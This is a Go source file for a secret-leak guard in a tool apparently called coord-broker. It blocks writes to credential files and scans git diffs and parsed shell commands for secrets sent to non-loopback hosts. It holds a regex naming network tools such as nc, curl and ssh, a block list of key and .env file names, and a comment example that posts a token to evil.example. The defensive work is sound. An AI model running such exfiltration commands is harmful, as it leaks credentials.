package hooks

import (
	"context"
	"fmt"
	"net/url"
	"os/exec"
	"path"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"

	"github.com/Jin-Doh/coord-broker/internal/crypto"
	"github.com/Jin-Doh/coord-broker/internal/policy"
	"mvdan.cc/sh/v3/syntax"
)

// SecretCheckResult captures structured, zero-secret-echo details of a secret-guard scan.
type SecretCheckResult struct {
	Blocked     bool
	Rule        string
	File        string
	Line        int
	IsHeuristic bool
	PayloadHash string
	Reason      string
}

var (
	safeEnvTemplateNames = map[string]bool{
		".env.example":  true,
		".env.sample":   true,
		".env.template": true,
		".env.schema":   true,
	}
	blockedSecretFileNames = map[string]bool{
		".env":             true,
		".env.local":       true,
		".env.production":  true,
		".env.development": true,
		".env.staging":     true,
		".zshenv":          true,
		"id_rsa":           true,
		"id_ed25519":       true,
	}
	blockedSecretExts = map[string]bool{
		".pem": true,
		".key": true,
	}
	cmdNetworkBinRe = regexp.MustCompile(`(?i)\b(curl|wget|http|httpie|ssh|scp|rsync|nc|ncat)\b`)
	diffHunkStartRe = regexp.MustCompile(`^@@ -\d+(?:,\d+)? \+(\d+)(?:,\d+)? @@`)
)

func isPlaintextSecretFile(targetPath string) bool {
	cleanPath := strings.TrimSpace(targetPath)
	if cleanPath == "" {
		return false
	}
	base := strings.ToLower(filepath.Base(cleanPath))
	if safeEnvTemplateNames[base] {
		return false
	}
	return blockedSecretFileNames[base] || blockedSecretExts[strings.ToLower(filepath.Ext(base))]
}

func formatSecretReason(isHeuristic bool, rule, file string, line int) string {
	kind := "hard"
	if isHeuristic {
		kind = "heuristic"
	}
	if file == "" || file == "." {
		file = "payload"
	}
	if line > 0 {
		return fmt.Sprintf("ZERO_SECRET_EXFIL [%s]: detected %s in %s:%d", kind, rule, file, line)
	}
	return fmt.Sprintf("ZERO_SECRET_EXFIL [%s]: detected %s in %s", kind, rule, file)
}

func formatCommandSecretReason(isHeuristic bool, rule string, line int) string {
	kind := "hard"
	if isHeuristic {
		kind = "heuristic"
	}
	if line <= 0 {
		line = 1
	}
	return fmt.Sprintf("ZERO_SECRET_EXFIL [%s]: detected %s in command arguments (command:%d)", kind, rule, line)
}

// CheckFileWriteSecrets blocks writes to plaintext secret files (except safe templates)
// and scans non-test/non-fixture file content for Hard Axiom and code-aware Heuristic secrets.
// Returned reasons never echo the raw secret value.
func CheckFileWriteSecrets(targetPath, content string) (blocked bool, reason string) {
	res := CheckFileWriteSecretsDetailed(targetPath, content, nil)
	return res.Blocked, res.Reason
}

func fileWritePayloadHash(cleanPath, content string) string {
	return crypto.SHA256Hex([]byte("file_write\x00" + filepath.Clean(cleanPath) + "\x00" + content))
}

// CheckFileWriteSecretsDetailed performs a structured secret-guard scan on a file write payload.
// ignoreHeuristicPaths ONLY exempts heuristic secret_pattern hits; Hard Axiom secret formats
// and plaintext secret filenames are NEVER bypassed.
func CheckFileWriteSecretsDetailed(targetPath, content string, ignoreHeuristicPaths []string) SecretCheckResult {
	cleanPath := strings.TrimSpace(targetPath)

	if isPlaintextSecretFile(cleanPath) {
		base := filepath.Base(cleanPath)
		return SecretCheckResult{
			Blocked:     true,
			Rule:        "plaintext_secret_file",
			File:        base,
			Line:        0,
			IsHeuristic: false,
			PayloadHash: fileWritePayloadHash(cleanPath, content),
			Reason:      fmt.Sprintf("ZERO_SECRET_EXFIL [hard]: writing plaintext secret file %q is forbidden", base),
		}
	}

	if content == "" || isTestOrFixturePath(cleanPath) {
		return SecretCheckResult{}
	}

	skipHeuristic := matchesIgnoreHeuristicPath(cleanPath, ignoreHeuristicPaths)
	match, lineNum, ok := detectSecretInTextDetailed(content, false, skipHeuristic)
	if !ok {
		return SecretCheckResult{}
	}

	label := filepath.Base(cleanPath)
	if label == "" || label == "." {
		label = "payload"
	}
	return SecretCheckResult{
		Blocked:     true,
		Rule:        match.Rule,
		File:        label,
		Line:        lineNum,
		IsHeuristic: match.IsHeuristic,
		PayloadHash: fileWritePayloadHash(cleanPath, content),
		Reason:      formatSecretReason(match.IsHeuristic, match.Rule, label, lineNum),
	}
}

// CheckGitDiffSecrets scans added lines in git diff for Hard Axiom and code-aware Heuristic secrets.
// When stagedOnly is true it inspects `git diff --cached`; otherwise it inspects
// `@{u}..HEAD` (falling back to `origin/main..HEAD` when no upstream is configured).
// Returned reasons never echo the raw secret value.
func CheckGitDiffSecrets(ctx context.Context, wtPath string, stagedOnly bool) (blocked bool, reason string) {
	res := CheckGitDiffSecretsDetailed(ctx, wtPath, stagedOnly, nil)
	return res.Blocked, res.Reason
}

// CheckGitDiffSecretsDetailed performs a structured secret-guard scan on git diff added lines.
// Hard Axiom hits always take priority over heuristic hits across the entire diff, and
// ignoreHeuristicPaths ONLY exempts heuristic secret_pattern hits.
func CheckGitDiffSecretsDetailed(ctx context.Context, wtPath string, stagedOnly bool, ignoreHeuristicPaths []string) SecretCheckResult {
	return checkGitDiffSecretsDetailedWithAll(ctx, wtPath, stagedOnly, false, ignoreHeuristicPaths)
}

func checkGitDiffSecretsDetailedWithAll(ctx context.Context, wtPath string, stagedOnly bool, includeUnstagedTracked bool, ignoreHeuristicPaths []string) SecretCheckResult {
	wt := strings.TrimSpace(wtPath)
	if wt == "" {
		return SecretCheckResult{}
	}

	var out []byte
	var err error
	mode := "push"
	if stagedOnly {
		mode = "staged"
		if includeUnstagedTracked {
			// `git commit -a` commits both staged changes and unstaged modifications to tracked files.
			// `git diff HEAD` captures that exact tree diff; fall back to `--cached` on unborn HEAD.
			out, err = exec.CommandContext(ctx, "git", "-C", wt, "diff", "HEAD", "-U0", "--no-color").Output()
			if err != nil {
				out, err = exec.CommandContext(ctx, "git", "-C", wt, "diff", "--cached", "-U0", "--no-color").Output()
				if err != nil {
					return SecretCheckResult{}
				}
			}
		} else {
			out, err = exec.CommandContext(ctx, "git", "-C", wt, "diff", "--cached", "-U0", "--no-color").Output()
			if err != nil {
				return SecretCheckResult{}
			}
		}
	} else {
		out, err = exec.CommandContext(ctx, "git", "-C", wt, "diff", "-U0", "--no-color", "@{u}..HEAD").Output()
		if err != nil {
			out, err = exec.CommandContext(ctx, "git", "-C", wt, "diff", "-U0", "--no-color", "origin/main..HEAD").Output()
			if err != nil {
				return SecretCheckResult{}
			}
		}
	}
	if len(out) == 0 {
		return SecretCheckResult{}
	}

	computeDiffHash := func() string {
		return crypto.SHA256Hex([]byte("git_diff\x00" + mode + "\x00" + string(out)))
	}

	currentFile := ""
	skipFile := false
	skipHeuristic := false
	newLine := 0
	var firstHeuristic SecretCheckResult

	for _, line := range strings.Split(string(out), "\n") {
		if strings.HasPrefix(line, "+++ b/") {
			currentFile = strings.TrimPrefix(line, "+++ b/")
			skipFile = isTestOrFixturePath(currentFile)
			skipHeuristic = matchesIgnoreHeuristicPath(currentFile, ignoreHeuristicPaths)
			newLine = 0
			// Always block plaintext secret files even inside testdata/__fixtures__ (matches CheckFileWriteSecretsDetailed).
			if isPlaintextSecretFile(currentFile) {
				return SecretCheckResult{
					Blocked:     true,
					Rule:        "plaintext_secret_file",
					File:        currentFile,
					Line:        0,
					IsHeuristic: false,
					PayloadHash: computeDiffHash(),
					Reason:      fmt.Sprintf("ZERO_SECRET_EXFIL [hard]: writing plaintext secret file %q is forbidden", filepath.Base(currentFile)),
				}
			}
			continue
		}
		if strings.HasPrefix(line, "+++ ") {
			currentFile = ""
			skipFile = true
			skipHeuristic = false
			newLine = 0
			continue
		}
		if strings.HasPrefix(line, "@@ ") {
			if m := diffHunkStartRe.FindStringSubmatch(line); len(m) == 2 {
				if n, parseErr := strconv.Atoi(m[1]); parseErr == nil {
					newLine = n
				}
			}
			continue
		}
		if skipFile {
			continue
		}
		if strings.HasPrefix(line, " ") {
			if newLine > 0 {
				newLine++
			}
			continue
		}
		if !strings.HasPrefix(line, "+") || strings.HasPrefix(line, "+++") {
			continue
		}

		added := strings.TrimPrefix(line, "+")
		lineNum := newLine
		if lineNum <= 0 {
			lineNum = 1
		}
		if newLine > 0 {
			newLine++
		}

		// Always check Hard Axiom first (never bypassable).
		if rule, ok := policy.DetectHardSecretInLine(added); ok {
			fileLabel := currentFile
			if fileLabel == "" {
				fileLabel = "diff"
			}
			return SecretCheckResult{
				Blocked:     true,
				Rule:        rule,
				File:        fileLabel,
				Line:        lineNum,
				IsHeuristic: false,
				PayloadHash: computeDiffHash(),
				Reason:      formatSecretReason(false, rule, fileLabel, lineNum),
			}
		}

		if !skipHeuristic && !firstHeuristic.Blocked {
			if rule, ok := policy.DetectHeuristicSecretInLine(added, false); ok {
				fileLabel := currentFile
				if fileLabel == "" {
					fileLabel = "diff"
				}
				firstHeuristic = SecretCheckResult{
					Blocked:     true,
					Rule:        rule,
					File:        fileLabel,
					Line:        lineNum,
					IsHeuristic: true,
					Reason:      formatSecretReason(true, rule, fileLabel, lineNum),
				}
			}
		}
	}

	if firstHeuristic.Blocked {
		firstHeuristic.PayloadHash = computeDiffHash()
	}
	return firstHeuristic
}

// CheckCommandSecrets inspects non-loopback HTTP/remote commands for literal secret tokens
// in arguments, headers, or payloads. Environment variable references ($VAR / ${VAR}),
// placeholders, and strictly loopback HTTP target URLs are allowed.
// Non-HTTP remote tools (ssh/scp/rsync/nc/ncat) are never exempted by loopback URLs.
// Returned reasons never echo the secret.
func CheckCommandSecrets(cmdLine string) (blocked bool, reason string) {
	res := CheckCommandSecretsDetailed(cmdLine)
	return res.Blocked, res.Reason
}

// CheckCommandSecretsDetailed performs a structured secret-guard scan on a shell command line.
// Hard Axiom hits always take priority over heuristic hits across parsed command calls.
func CheckCommandSecretsDetailed(cmdLine string) SecretCheckResult {
	trimmed := strings.TrimSpace(cmdLine)
	if trimmed == "" {
		return SecretCheckResult{}
	}

	computeCmdHash := func() string {
		return crypto.SHA256Hex([]byte("command\x00" + trimmed))
	}

	var (
		hardHit      SecretCheckResult
		heuristicHit SecretCheckResult
	)
	recordScan := func(text string, baseLine int) {
		if hardHit.Blocked || strings.TrimSpace(text) == "" {
			return
		}
		if baseLine <= 0 {
			baseLine = 1
		}
		if match, relLine, found := detectSecretInTextDetailed(text, true, heuristicHit.Blocked); found {
			lineNum := baseLine + relLine - 1
			if !match.IsHeuristic {
				hardHit = SecretCheckResult{
					Blocked:     true,
					Rule:        match.Rule,
					File:        "command",
					Line:        lineNum,
					IsHeuristic: false,
					PayloadHash: computeCmdHash(),
					Reason:      formatCommandSecretReason(false, match.Rule, lineNum),
				}
				return
			}
			if !heuristicHit.Blocked {
				heuristicHit = SecretCheckResult{
					Blocked:     true,
					Rule:        match.Rule,
					File:        "command",
					Line:        lineNum,
					IsHeuristic: true,
					Reason:      formatCommandSecretReason(true, match.Rule, lineNum),
				}
			}
		}
	}

	var inspectScript func(src string, depth int) bool
	inspectScript = func(src string, depth int) bool {
		if depth > 4 || strings.TrimSpace(src) == "" {
			return false
		}
		parser := syntax.NewParser(syntax.Variant(syntax.LangBash))
		file, err := parser.Parse(strings.NewReader(src), "cmd")
		if err != nil {
			// Fail closed on unparseable shell syntax when any network binary name appears.
			if cmdNetworkBinRe.MatchString(src) {
				recordScan(src, 1)
				return true
			}
			return false
		}

		hasNonLoopbackNet := false
		hasProxyEnv := scriptHasProxyEnvAssign(file)
		syntax.Walk(file, func(n syntax.Node) bool {
			if n == nil {
				return false
			}
			switch node := n.(type) {
			case *syntax.BinaryCmd:
				if (node.Op == syntax.Pipe || node.Op == syntax.PipeAll) && node.Y != nil {
					if rhsCall, ok := node.Y.Cmd.(*syntax.CallExpr); ok && len(rhsCall.Args) > 0 {
						rhsArgs := make([]string, len(rhsCall.Args))
						for i, w := range rhsCall.Args {
							rhsArgs[i] = cmdWordText(w)
						}
						exe, _, _ := unwrapSecretCmdArgs(rhsArgs)
						if isGateShell(strings.ToLower(filepath.Base(exe))) {
							if piped := extractPipedScriptLiteralsWithState(node.X, newShellEvalState("")); piped != "" {
								if inspectScript(piped, depth+1) {
									hasNonLoopbackNet = true
								}
							}
						}
					}
				}
				return true

			case *syntax.Stmt:
				call, ok := node.Cmd.(*syntax.CallExpr)
				if !ok || len(call.Args) == 0 {
					return true
				}
				args := make([]string, len(call.Args))
				for i, w := range call.Args {
					args[i] = cmdWordText(w)
				}
				exe, rest, splitScripts := unwrapSecretCmdArgs(args)
				for _, sp := range splitScripts {
					if inspectScript(sp, depth+1) {
						hasNonLoopbackNet = true
					}
				}
				if exe == "" {
					return true
				}
				base := strings.ToLower(filepath.Base(exe))
				if isGateShell(base) {
					if inline, ok := extractGateShellScript(rest); ok {
						if inspectScript(inline, depth+1) {
							hasNonLoopbackNet = true
						}
					}
					for _, redir := range node.Redirs {
						if body := extractSecretRedirBody(redir); body != "" {
							if inspectScript(body, depth+1) {
								hasNonLoopbackNet = true
							}
						}
					}
					return true
				}
				if base == "eval" && len(rest) > 0 {
					if inspectScript(strings.Join(rest, " "), depth+1) {
						hasNonLoopbackNet = true
					}
					return true
				}
				switch base {
				case "curl", "wget", "http", "httpie":
					if !hasProxyEnv && allHTTPTargetsLoopbackArgs(base, rest) {
						return true
					}
					hasNonLoopbackNet = true
				case "ssh", "scp", "rsync", "nc", "ncat":
					// Never exempt non-HTTP remote commands based on embedded loopback URLs.
					hasNonLoopbackNet = true
				default:
					return true
				}

				callLine := int(call.Pos().Line())
				if callLine <= 0 {
					callLine = 1
				}
				recordScan(strings.Join(args, " "), callLine)
				for _, as := range call.Assigns {
					if as == nil {
						continue
					}
					var ab strings.Builder
					if as.Name != nil {
						ab.WriteString(as.Name.Value)
						ab.WriteByte('=')
					}
					if as.Value != nil {
						ab.WriteString(cmdWordText(as.Value))
					}
					recordScan(ab.String(), int(as.Pos().Line()))
				}
				for _, redir := range node.Redirs {
					if body := extractSecretRedirBody(redir); body != "" {
						recordScan(body, int(redir.Pos().Line()))
					}
				}
				return true
			}
			return true
		})

		if hasNonLoopbackNet && !hardHit.Blocked {
			// A non-loopback network binary is present in this command/script:
			// scan ALL assignments, call args, heredocs/herestrings (decoded via cmdWordText to defeat
			// quote-splitting) AND the entire raw command text (catching pipelines like `echo AKIA... | curl`
			// and multi-statement flows like `TOK=AKIA...; curl -d "$TOK" https://evil.example`).
			syntax.Walk(file, func(n syntax.Node) bool {
				if hardHit.Blocked || n == nil {
					return false
				}
				switch node := n.(type) {
				case *syntax.Assign:
					var ab strings.Builder
					if node.Name != nil {
						ab.WriteString(node.Name.Value)
						ab.WriteByte('=')
					}
					if node.Value != nil {
						ab.WriteString(cmdWordText(node.Value))
					}
					recordScan(ab.String(), int(node.Pos().Line()))
				case *syntax.CallExpr:
					if len(node.Args) > 0 {
						parts := make([]string, len(node.Args))
						for i, w := range node.Args {
							parts[i] = cmdWordText(w)
						}
						recordScan(strings.Join(parts, " "), int(node.Pos().Line()))
					}
				case *syntax.Redirect:
					if body := extractSecretRedirBody(node); body != "" {
						recordScan(body, int(node.Pos().Line()))
					}
				}
				return true
			})
			recordScan(src, 1)
		}
		return hasNonLoopbackNet
	}

	inspectScript(trimmed, 0)

	if hardHit.Blocked {
		return hardHit
	}
	if heuristicHit.Blocked {
		heuristicHit.PayloadHash = computeCmdHash()
	}
	return heuristicHit
}

func extractSecretRedirBody(redir *syntax.Redirect) string {
	if redir == nil {
		return ""
	}
	switch redir.Op {
	case syntax.Hdoc, syntax.DashHdoc:
		if redir.Hdoc != nil {
			return cmdWordText(redir.Hdoc)
		}
	case syntax.WordHdoc:
		if redir.Word != nil {
			return cmdWordText(redir.Word)
		}
	}
	return ""
}

func unwrapSecretCmdArgs(args []string) (exe string, rest []string, splitScripts []string) {
	cur := args
	for len(cur) > 0 {
		base := strings.ToLower(filepath.Base(cur[0]))
		switch base {
		case "command", "exec", "nohup", "time", "builtin":
			i := 1
			for i < len(cur) {
				tok := cur[i]
				if tok == "--" {
					i++
					break
				}
				if strings.HasPrefix(tok, "-") && tok != "-" {
					if base == "exec" && tok == "-a" && i+1 < len(cur) {
						i += 2
						continue
					}
					i++
					continue
				}
				break
			}
			cur = cur[i:]
		case "env":
			i := 1
			for i < len(cur) {
				tok := cur[i]
				if tok == "--" {
					i++
					break
				}
				if tok == "-S" || tok == "--split-string" {
					if i+1 < len(cur) {
						splitScripts = append(splitScripts, cur[i+1])
						i += 2
						continue
					}
				}
				if strings.HasPrefix(tok, "-S") && len(tok) > 2 {
					splitScripts = append(splitScripts, tok[2:])
					i++
					continue
				}
				if strings.HasPrefix(tok, "--split-string=") {
					splitScripts = append(splitScripts, strings.TrimPrefix(tok, "--split-string="))
					i++
					continue
				}
				if tok == "-u" || tok == "--unset" || tok == "-C" || tok == "--chdir" {
					if i+1 < len(cur) {
						i += 2
						continue
					}
				}
				if strings.HasPrefix(tok, "-") && tok != "-" {
					i++
					continue
				}
				if idx := strings.IndexByte(tok, '='); idx > 0 {
					i++
					continue
				}
				break
			}
			cur = cur[i:]
		case "nice":
			i := 1
			for i < len(cur) {
				tok := cur[i]
				if tok == "--" {
					i++
					break
				}
				if tok == "-n" || tok == "--adjustment" {
					if i+1 < len(cur) {
						i += 2
						continue
					}
				}
				if strings.HasPrefix(tok, "-") && tok != "-" {
					i++
					continue
				}
				break
			}
			cur = cur[i:]
		case "timeout":
			i := 1
			for i < len(cur) {
				tok := cur[i]
				if tok == "--" {
					i++
					break
				}
				if tok == "-s" || tok == "--signal" || tok == "-k" || tok == "--kill-after" {
					if i+1 < len(cur) {
						i += 2
						continue
					}
				}
				if strings.HasPrefix(tok, "-") && tok != "-" {
					i++
					continue
				}
				break
			}
			// Skip timeout duration argument.
			if i < len(cur) {
				i++
			}
			cur = cur[i:]
		case "sudo":
			i := 1
			for i < len(cur) {
				tok := cur[i]
				if tok == "--" {
					i++
					break
				}
				if tok == "-u" || tok == "--user" || tok == "-g" || tok == "--group" || tok == "-C" || tok == "-p" || tok == "-r" || tok == "-t" || tok == "-h" {
					if i+1 < len(cur) {
						i += 2
						continue
					}
				}
				if strings.HasPrefix(tok, "-") && tok != "-" {
					i++
					continue
				}
				if idx := strings.IndexByte(tok, '='); idx > 0 {
					i++
					continue
				}
				break
			}
			cur = cur[i:]
		default:
			return cur[0], cur[1:], splitScripts
		}
	}
	return "", nil, splitScripts
}

func isTestOrFixturePath(p string) bool {
	if p == "" {
		return false
	}
	norm := strings.ToLower(strings.ReplaceAll(p, "\\", "/"))
	base := filepath.Base(norm)
	for _, suffix := range []string{
		"_test.go",
		".test.ts", ".test.tsx", ".test.js", ".test.jsx",
		".spec.ts", ".spec.tsx", ".spec.js", ".spec.jsx",
	} {
		if strings.HasSuffix(base, suffix) {
			return true
		}
	}
	for _, dir := range []string{
		"/testdata/", "testdata/",
		"/__fixtures__/", "__fixtures__/",
		"/__mocks__/", "__mocks__/",
	} {
		if strings.Contains(norm, dir) {
			return true
		}
	}
	return false
}

func matchesIgnoreHeuristicPath(targetPath string, ignorePatterns []string) bool {
	if len(ignorePatterns) == 0 || strings.TrimSpace(targetPath) == "" {
		return false
	}
	normPath := normalizeGuardPath(targetPath)
	base := path.Base(normPath)
	for _, rawPat := range ignorePatterns {
		pat := normalizeGuardPath(rawPat)
		if pat == "" {
			continue
		}
		if strings.HasPrefix(pat, "**/") {
			if matchesIgnoreHeuristicPath(normPath, []string{strings.TrimPrefix(pat, "**/")}) {
				return true
			}
			continue
		}
		if strings.HasSuffix(pat, "/**") {
			prefix := strings.TrimSuffix(pat, "**")
			if strings.HasPrefix(normPath, prefix) || strings.Contains(normPath, "/"+prefix) {
				return true
			}
			continue
		}
		if strings.HasSuffix(pat, "/") {
			if strings.HasPrefix(normPath, pat) || strings.Contains(normPath, "/"+pat) {
				return true
			}
			continue
		}
		if normPath == pat || strings.HasSuffix(normPath, "/"+pat) {
			return true
		}
		if ok, _ := path.Match(pat, normPath); ok {
			return true
		}
		if !strings.Contains(pat, "/") {
			if ok, _ := path.Match(pat, base); ok {
				return true
			}
			continue
		}
		// Support relative glob pattern against an absolute targetPath by matching trailing segments.
		patSegs := strings.Count(pat, "/") + 1
		pathParts := strings.Split(normPath, "/")
		if len(pathParts) >= patSegs {
			suffix := strings.Join(pathParts[len(pathParts)-patSegs:], "/")
			if ok, _ := path.Match(pat, suffix); ok {
				return true
			}
		}
	}
	return false
}

func normalizeGuardPath(p string) string {
	s := strings.TrimSpace(p)
	if s == "" {
		return ""
	}
	trailingSlash := strings.HasSuffix(s, "/") || strings.HasSuffix(s, "\\")
	s = strings.ReplaceAll(s, "\\", "/")
	s = path.Clean(s)
	s = strings.TrimPrefix(s, "./")
	if s == "." {
		return ""
	}
	if trailingSlash && !strings.HasSuffix(s, "/") {
		s += "/"
	}
	return s
}

func detectSecretInTextDetailed(text string, allowUnquoted bool, skipHeuristic bool) (policy.SecretMatch, int, bool) {
	var (
		firstHeuristic     policy.SecretMatch
		firstHeuristicLine int
		hasHeuristic       bool
	)
	lineNum := 0
	s := text
	for len(s) > 0 {
		lineNum++
		var line string
		if idx := strings.IndexByte(s, '\n'); idx >= 0 {
			line = s[:idx]
			s = s[idx+1:]
		} else {
			line = s
			s = ""
		}
		// Hard Axiom always takes priority over heuristic hits.
		if rule, ok := policy.DetectHardSecretInLine(line); ok {
			return policy.SecretMatch{Rule: rule, IsHeuristic: false}, lineNum, true
		}
		if !skipHeuristic && !hasHeuristic {
			if rule, ok := policy.DetectHeuristicSecretInLine(line, allowUnquoted); ok {
				firstHeuristic = policy.SecretMatch{Rule: rule, IsHeuristic: true}
				firstHeuristicLine = lineNum
				hasHeuristic = true
			}
		}
	}
	if hasHeuristic {
		return firstHeuristic, firstHeuristicLine, true
	}
	return policy.SecretMatch{}, 0, false
}

func cmdWordText(w *syntax.Word) string {
	if w == nil {
		return ""
	}
	var b strings.Builder
	for _, part := range w.Parts {
		switch p := part.(type) {
		case *syntax.Lit:
			b.WriteString(unescapeUnquotedLit(p.Value))
		case *syntax.SglQuoted:
			b.WriteString(p.Value)
		case *syntax.DblQuoted:
			for _, inner := range p.Parts {
				if lit, ok := inner.(*syntax.Lit); ok {
					b.WriteString(unescapeDblQuotedLit(lit.Value))
				} else {
					var buf strings.Builder
					_ = syntax.NewPrinter(syntax.Minify(true)).Print(&buf, inner)
					b.WriteString(buf.String())
				}
			}
		default:
			var buf strings.Builder
			_ = syntax.NewPrinter(syntax.Minify(true)).Print(&buf, part)
			b.WriteString(buf.String())
		}
	}
	return b.String()
}

func isUnsafeLoopbackBypassFlag(base, tok string) bool {
	if !strings.HasPrefix(tok, "-") || tok == "-" || tok == "--" {
		return false
	}
	if strings.HasPrefix(tok, "--") {
		flagName := strings.ToLower(tok)
		if eq := strings.IndexByte(flagName, '='); eq >= 0 {
			flagName = flagName[:eq]
		}
		switch flagName {
		case "--resolve", "--connect-to",
			"--proxy", "--proxy1.0", "--preproxy",
			"--socks4", "--socks4a", "--socks5", "--socks5-hostname",
			"--config",
			"--netrc", "--netrc-file", "--netrc-optional",
			"--next":
			return true
		case "--execute", "--input-file", "--use-proxy":
			return base == "wget"
		}
		return false
	}
	// Short flags (including combined short flags and attached forms like `-xhttp://...`, `-K/tmp/cfg`, `-sK`).
	if tok == "-:" {
		return true
	}
	for i := 1; i < len(tok); i++ {
		ch := tok[i]
		switch ch {
		case 'x', 'K':
			return true
		case 'e', 'i':
			if base == "wget" {
				return true
			}
			if ch == 'e' {
				// curl `-e` takes a referer argument; stop scanning attached characters.
				return false
			}
		case 'X', 'H', 'd', 'F', 'o', 'O', 'P', 'u', 'A', 'b', 'c', 'T', 'm', 'w':
			// Known short value flags: remaining characters in this token are the flag's value.
			return false
		}
	}
	return false
}

func allHTTPTargetsLoopbackArgs(base string, rest []string) bool {
	var targets []string
	valueFlags := map[string]bool{
		"-X": true, "--request": true,
		"-H": true, "--header": true,
		"-d": true, "--data": true, "--data-raw": true, "--data-binary": true,
		"--data-urlencode": true, "--data-ascii": true, "--json": true,
		"-F": true, "--form": true, "--form-string": true,
		"-o": true, "--output": true, "-P": true, "--directory-prefix": true,
		"-u": true, "--user": true,
		"-A": true, "--user-agent": true,
		"-e": true, "--referer": true,
		"-b": true, "--cookie": true, "-c": true, "--cookie-jar": true,
		"-T": true, "--upload-file": true,
		"-m": true, "--max-time": true, "--connect-timeout": true,
		"-w": true, "--write-out": true,
	}
	if base == "wget" {
		valueFlags["-O"] = true
		valueFlags["--output-document"] = true
		valueFlags["--post-data"] = true
		valueFlags["--post-file"] = true
		valueFlags["--body-data"] = true
		valueFlags["--body-file"] = true
		valueFlags["--method"] = true
	}
	for i := 0; i < len(rest); i++ {
		tok := rest[i]
		if tok == "--" {
			targets = append(targets, rest[i+1:]...)
			break
		}
		if isUnsafeLoopbackBypassFlag(base, tok) {
			return false
		}
		if tok == "--url" && i+1 < len(rest) {
			targets = append(targets, rest[i+1])
			i++
			continue
		}
		if strings.HasPrefix(tok, "--url=") {
			targets = append(targets, strings.TrimPrefix(tok, "--url="))
			continue
		}
		if strings.HasPrefix(tok, "-") {
			if valueFlags[tok] {
				i++
			}
			continue
		}
		targets = append(targets, tok)
	}
	if len(targets) == 0 {
		return false
	}
	for _, raw := range targets {
		u, err := url.Parse(strings.TrimSpace(raw))
		if err != nil {
			return false
		}
		scheme := strings.ToLower(u.Scheme)
		if scheme != "http" && scheme != "https" {
			return false
		}
		host := strings.ToLower(u.Hostname())
		if host == "" {
			return false
		}
		if host != "localhost" && !strings.HasSuffix(host, ".localhost") && host != "127.0.0.1" && host != "::1" {
			return false
		}
	}
	return true
}

func scriptHasProxyEnvAssign(file *syntax.File) bool {
	if file == nil {
		return false
	}
	found := false
	syntax.Walk(file, func(n syntax.Node) bool {
		if found || n == nil {
			return false
		}
		as, ok := n.(*syntax.Assign)
		if !ok || as.Name == nil {
			return true
		}
		switch strings.ToLower(as.Name.Value) {
		case "http_proxy", "https_proxy", "all_proxy", "curl_home", "netrc", "wgetrc":
			found = true
			return false
		}
		return true
	})
	return found
}
